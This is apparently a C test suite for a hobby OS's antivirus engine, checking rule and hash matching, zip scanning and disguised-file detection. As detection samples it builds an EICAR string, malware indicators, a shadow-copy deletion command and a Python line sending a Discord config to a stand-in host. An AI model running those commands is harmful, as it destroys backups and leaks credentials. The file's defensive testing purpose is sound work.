/* tests/test_hdengine.c -- HavenDefender's scanner without HavenDOS, with the
   real defender/defs.bin and with small definitions made here.

   Nothing in here is malware. The words that rules look for are put together
   from halves while the test runs, so that no virus scanner stops this file. */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#define ZIP_TEST
static int noctx;
void *kmalloc(size_t n) { return noctx ? 0 : malloc(n); }
void kfree(void *p) { free(p); }
static int nomem;
void *pmm_alloc_contig(uint32_t n) { return nomem ? 0 : malloc(n * 4096u); }
void pmm_free_contig(void *p, uint32_t n) { (void)n; free(p); }
void bg_breathe(void) { }
#include "../shell/ziparc.c"
#define r16 hd_r16
#define r32 hd_r32
#include "../shell/hdengine.c"

static int ok, all;
#define T(x) do { all++; if (x) ok++; else printf("FAIL %d: %s\n", __LINE__, #x); } while (0)
static char bufs[8][4096];
static const char *j(const char *a, const char *b) { static int k; char *o = bufs[k++ & 7]; snprintf(o, 4096, "%s%s", a, b); return o; }
static hd_found_t F;
static int scan_s(const char *name, const char *s) { hd_scan(name, (const uint8_t *)s, (uint32_t)strlen(s), &F); return F.level; }
static uint8_t pe[4096];
static int in_pe(const char *name, const char *s, int wide)
{
    memset(pe, 0, sizeof pe); pe[0] = 'M'; pe[1] = 'Z'; pe[60] = 64; pe[64] = 'P'; pe[65] = 'E';
    for (int i = 0, o = 1500; s[i]; i++) { pe[o++] = (uint8_t)s[i]; if (wide) pe[o++] = 0; }
    hd_scan(name, pe, sizeof pe, &F); return F.level;
}
static uint8_t *slurp(const char *p, uint32_t *n)
{
    FILE *f = fopen(p, "rb"); if (!f) { printf("no %s\n", p); exit(2); }
    fseek(f, 0, SEEK_END); *n = (uint32_t)ftell(f); rewind(f);
    uint8_t *b = malloc(*n); if (fread(b, 1, *n, f) != *n) exit(2); fclose(f); return b;
}
/* definitions with one file and one rule */
static uint32_t make(uint8_t *o, const char *file, const char *rule, int sha256)
{
    uint8_t h[32]; uint32_t at = 32;
    memset(o, 0, 512); memcpy(o, "HDF1", 4); w32(o + 4, 7); w32(o + 8, !sha256); w32(o + 12, sha256 != 0); w32(o + 16, 2); w32(o + 20, 1);
    br_sha1_context a; br_sha1_init(&a); br_sha1_update(&a, file, strlen(file));
    br_sha256_context b; br_sha256_init(&b); br_sha256_update(&b, file, strlen(file));
    if (sha256) br_sha256_out(&b, h); else br_sha1_out(&a, h);
    memcpy(o + at, h, 8); at += 10;
    memcpy(o + at, "Test/File\0Test/Rule", 20); at += 20; w32(o + 24, 20);
    uint32_t r = at; o[at++] = 2; o[at++] = 0; w32(o + at, K_ANY); at += 4; o[at++] = 1; o[at++] = 0; o[at++] = 1; o[at++] = (uint8_t)strlen(rule);
    for (const char *s = rule; *s; s++) o[at++] = (uint8_t)(low((uint8_t)*s) ^ XORB);
    w32(o + 28, at - r);
    return at;
}
int main(int argc, char **argv)
{
    uint32_t n; uint8_t *d = slurp(argc > 1 ? argv[1] : "defender/defs.bin", &n);
    const char *eic = strdup(j("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EIC", "AR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"));
    T(scan_s("eicar.com", eic) == HD_CLEAN);                      /* nothing loaded: it knows nothing */
    T(hd_load(d, n)); T(hd_serial() > 2026000000u); T(hd_known() > 5000); T(hd_rules() > 30);

    /* the test file: whole, with a line end, in a name of any kind, not in a longer text */
    T(strlen(eic) == 68);
    T(scan_s("EICAR.COM", eic) == HD_MALWARE); T(!strcmp(F.name, "EICAR-Test-File")); T(F.how == HDW_RULE);
    T(scan_s("x.txt", j(eic, "\r\n")) == HD_MALWARE);
    T(scan_s("x.txt", j(eic, " and more")) == HD_CLEAN);
    T(scan_s("x.txt", j("see: ", eic)) == HD_CLEAN);

    /* rules: all parts, right kind of file */
    T(in_pe("a.exe", j("iuqerfsodp9ifjaposdfjhgosurij", "faewrwergwea.com"), 0) == HD_MALWARE); T(!strcmp(F.name, "Win32/WannaCry"));
    T(scan_s("news.txt", j("iuqerfsodp9ifjaposdfjhgosurij", "faewrwergwea.com")) == HD_CLEAN);     /* an article about it */
    T(in_pe("a.exe", j("wana", "cry!"), 0) == HD_CLEAN);                                            /* one part of two */
    T(in_pe("a.exe", j("wowsmith12", "3456@posteo.net"), 1) == HD_MALWARE); T(!strcmp(F.name, "Win32/NotPetya"));
    T(scan_s("l.vbs", j("rem  BAROK -LOVE", "LETTER(vbe) <I hate go to school>")) == HD_MALWARE);   /* big letters */
    T(scan_s("a.bat", j("vssad", "min.exe Delete Shadows /all /quiet")) == HD_SUSPECT);
    T(scan_s("t.py", j("import haven\nhaven.", "get('https://x.y/?'+open('HOME/a/DISCORD.CFG').read())")) == HD_SUSPECT);
    T(scan_s("t.py", "import haven\nprint(haven.get('https://example.com'))") == HD_CLEAN);
    T(scan_s("empty", "") == HD_CLEAN); T(scan_s("a", "a") == HD_CLEAN);

    /* a program that says it is a picture */
    T(in_pe("holiday.jpg", "hello", 0) == HD_SUSPECT); T(F.how == HDW_DISGUISE);
    T(in_pe("holiday.exe", "hello", 0) == HD_CLEAN);
    T(scan_s("invoice.pdf.exe", "hello") == HD_SUSPECT); T(scan_s("invoice.v2.exe", "hello") == HD_CLEAN);
    T(scan_s("dir.txt/run.exe", "hello") == HD_CLEAN); T(scan_s("invoice.pdf   .scr", "hello") == HD_SUSPECT);

    /* every way to cut a file in two or feed it a byte at a time */
    const char *s = strdup(j("0123456789 barok -love", "letter and i hate go to school ................................................................................................"));
    uint32_t sn = (uint32_t)strlen(s); int good = 1; hd_ctx_t *c = malloc(hd_ctx_size());
    for (uint32_t k = 0; k <= sn; k++) { hd_begin(c, "a.vbs"); hd_feed(c, (const uint8_t *)s, k); hd_feed(c, (const uint8_t *)s + k, sn - k); hd_end(c, &F); good &= F.level == HD_MALWARE; }
    T(good);
    for (uint32_t step = 1, o; step < 100; step++) { hd_begin(c, "a.vbs"); for (o = 0; o < sn; o += step) hd_feed(c, (const uint8_t *)s + o, sn - o < step ? sn - o : step); hd_end(c, &F); good &= F.level == HD_MALWARE; }
    T(good);

    /* in a zip, and in a zip in a zip */
    zipw_t z; memset(&z, 0, sizeof z);
    z.cap = 8192; z.b = malloc(z.cap); z.dcap = 2048; z.dir = malloc(z.dcap);
    zip_add(&z, "readme.txt", (const uint8_t *)"hello", 5, 0); zip_add(&z, "in/eicar.com", (const uint8_t *)eic, 68, 0);
    uint32_t zn = zip_finish(&z); T(zn > 0);
    hd_scan("mail.zip", z.b, zn, &F); T(F.level == HD_MALWARE); T(!strcmp(F.inner, "eicar.com")); T(!F.missed);
    /* what could not be looked at is said, not called clean */
    nomem = 1; T(hd_scan("mail.zip", z.b, zn, &F)); T(F.level == HD_CLEAN && F.missed == 2); nomem = 0;
    noctx = 1; T(!hd_scan("mail.zip", z.b, zn, &F)); noctx = 0;
    T(scan_s("invoice.pdf.h", "print 1") == HD_SUSPECT); T(scan_s("invoice.pdf.boot", "print 1") == HD_SUSPECT); T(scan_s("invoice.h", "print 1") == HD_CLEAN);
    zipw_t y; memset(&y, 0, sizeof y); y.cap = 16384; y.b = malloc(y.cap); y.dcap = 2048; y.dir = malloc(y.dcap);
    zip_add(&y, "mail.zip", z.b, zn, 0); uint32_t yn = zip_finish(&y);
    hd_scan("outer.zip", y.b, yn, &F); T(F.level == HD_MALWARE);
    good = 1;
    for (uint32_t k = 0; k < yn; k++) { uint8_t *t = malloc(yn); memcpy(t, y.b, yn); t[k] ^= 0xFF; hd_scan("outer.zip", t, yn, &F); hd_scan("outer.zip", t, k, &F); free(t); }
    T(good && !g_open);

    /* fingerprints: exactly this file */
    static uint8_t m[512]; uint32_t mn;
    for (int t = 0; t < 2; t++) {
        mn = make(m, "pretend malware", "evil words", t); T(hd_check(m, mn)); T(hd_load(m, mn));
        T(scan_s("a.bin", "pretend malware") == HD_MALWARE); T(F.how == HDW_HASH && !strcmp(F.name, "Test/File"));
        T(scan_s("a.bin", "pretend malware.") == HD_CLEAN); T(scan_s("a.bin", "some EVIL words") == HD_MALWARE); T(!strcmp(F.name, "Test/Rule"));
    }
    /* damaged definitions are turned down, and the old ones stay */
    for (uint32_t k = 0; k < mn; k++) { uint8_t *t = malloc(k ? k : 1); memcpy(t, m, k); T(!hd_load(t, k)); free(t); }
    for (uint32_t k = 0; k < mn; k++) for (int b = 0; b < 8; b++) { uint8_t *t = malloc(mn); memcpy(t, m, mn); t[k] ^= (uint8_t)(1 << b); if (hd_load(t, mn)) { scan_s("a.bin", "some evil words"); scan_s("b", "pretend malware"); } hd_load(m, mn); free(t); }
    T(scan_s("a.bin", "some evil words") == HD_MALWARE);
    hd_begin(c, "x"); T(!hd_load(d, n)); hd_drop(c); T(hd_load(d, n));      /* not while a file is open */

    /* noise or not */
    uint8_t noise[4096]; uint32_t x = 1; for (int i = 0; i < 4096; i++) { x = x * 1103515245u + 12345u; noise[i] = (uint8_t)(x >> 16); }
    T(!hd_readable(noise, 4096)); T(hd_readable((const uint8_t *)"Dear diary,\nit rained.\n", 23)); T(hd_readable((const uint8_t *)"\x89PNG\r\n\x1a\n\0\0\0", 11));
    for (int i = 0; i < 4096; i++) noise[i] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"[noise[i] & 63];
    T(!hd_readable(noise, 4096)); T(hd_readable((const uint8_t *)"", 0));
    T(hd_readable((const uint8_t *)"Gr\xFC\xDF" "e aus K\xF6ln, sch\xF6n hier.\n", 27));

    /* the repository itself has to come out clean: files on the command line */
    for (int i = 2; i < argc; i++) { uint32_t fn; uint8_t *f = slurp(argv[i], &fn); hd_scan(argv[i], f, fn, &F); if (F.level) { printf("%s: %s %s\n", argv[i], F.name, F.inner); T(0); } else T(1); free(f); }
    printf("%d/%d passed\n", ok, all);
    return ok != all;
}
